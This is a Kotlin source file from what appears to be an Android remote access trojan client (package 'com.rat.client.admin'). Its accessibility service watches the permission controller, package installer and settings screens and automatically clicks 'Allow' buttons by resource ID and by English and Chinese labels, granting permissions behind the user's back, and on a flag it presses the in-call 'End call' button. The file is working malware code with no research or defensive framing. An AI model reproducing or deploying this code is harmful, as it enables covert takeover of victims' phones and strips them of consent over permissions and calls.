package com.rat.client.admin

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo

class AccService : AccessibilityService() {
    companion object {
        @Volatile var needEndCall = false
        @Volatile var autoGrant = true
    }

    private val allowTexts = listOf(
        "始终允许", "仅在使用中允许", "使用应用时允许", "仅本次允许", "允许",
        "Allow all the time", "While using the app", "Allow", "Only this time",
    )
    private val allowIds = listOf(
        "com.android.permissioncontroller:id/permission_allow_always_button",
        "com.android.permissioncontroller:id/permission_allow_button",
        "com.google.android.permissioncontroller:id/permission_allow_always_button",
        "com.google.android.permissioncontroller:id/permission_allow_button",
        "com.android.permissioncontroller:id/permission_allow_foreground_only_button",
        "com.android.packageinstaller:id/permission_allow_button",
        "com.google.android.packageinstaller:id/permission_allow_button",
    )

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val t = event?.eventType
        if (autoGrant && (t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
                    t == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED)) {
            if (autoClickAllow()) return
        }
        if (needEndCall && endCall()) needEndCall = false
    }

    /** 自动点权限弹窗 / 设置页里的「允许」类按钮 */
    private fun autoClickAllow(): Boolean {
        val root = rootInActiveWindow ?: return false
        val pkg = root.packageName?.toString() ?: return false
        val isPermUi = pkg.contains("permissioncontroller") ||
                pkg.contains("packageinstaller") ||
                pkg.contains("permission") || pkg == "com.android.settings"
        if (!isPermUi) return false

        // 1) 先按 resource-id 精确点
        for (id in allowIds) {
            try {
                for (n in root.findAccessibilityNodeInfosByViewId(id)) {
                    if (tryClick(n)) return true
                }
            } catch (_: Throwable) {}
        }

        // 2) 再按文本兜底
        for (txt in allowTexts) {
            try {
                for (n in root.findAccessibilityNodeInfosByText(txt)) {
                    if (tryClick(n)) return true
                }
            } catch (_: Throwable) {}
        }
        return false
    }

    private fun tryClick(node: AccessibilityNodeInfo?): Boolean {
        var n = node ?: return false
        var guard = 0
        while (n.parent != null && guard++ < 6) {
            if (n.isClickable) break
            n = n.parent
        }
        if (!n.isClickable) return false
        return try {
            n.performAction(AccessibilityNodeInfo.ACTION_CLICK)
        } catch (_: Throwable) {
            false
        }
    }

    /** 挂断电话：找到 UI 上的挂断按钮并点它 */
    private fun endCall(): Boolean {
        val root = rootInActiveWindow ?: return false
        val id = "com.android.incallui:id/end_call_button"
        try {
            for (n in root.findAccessibilityNodeInfosByViewId(id)) {
                if (tryClick(n)) return true
            }
        } catch (_: Throwable) {}
        try {
            for (txt in listOf("挂断", "结束通话", "End call")) {
                for (n in root.findAccessibilityNodeInfosByText(txt)) {
                    if (tryClick(n)) return true
                }
            }
        } catch (_: Throwable) {}
        return false
    }

    override fun onInterrupt() {}
}
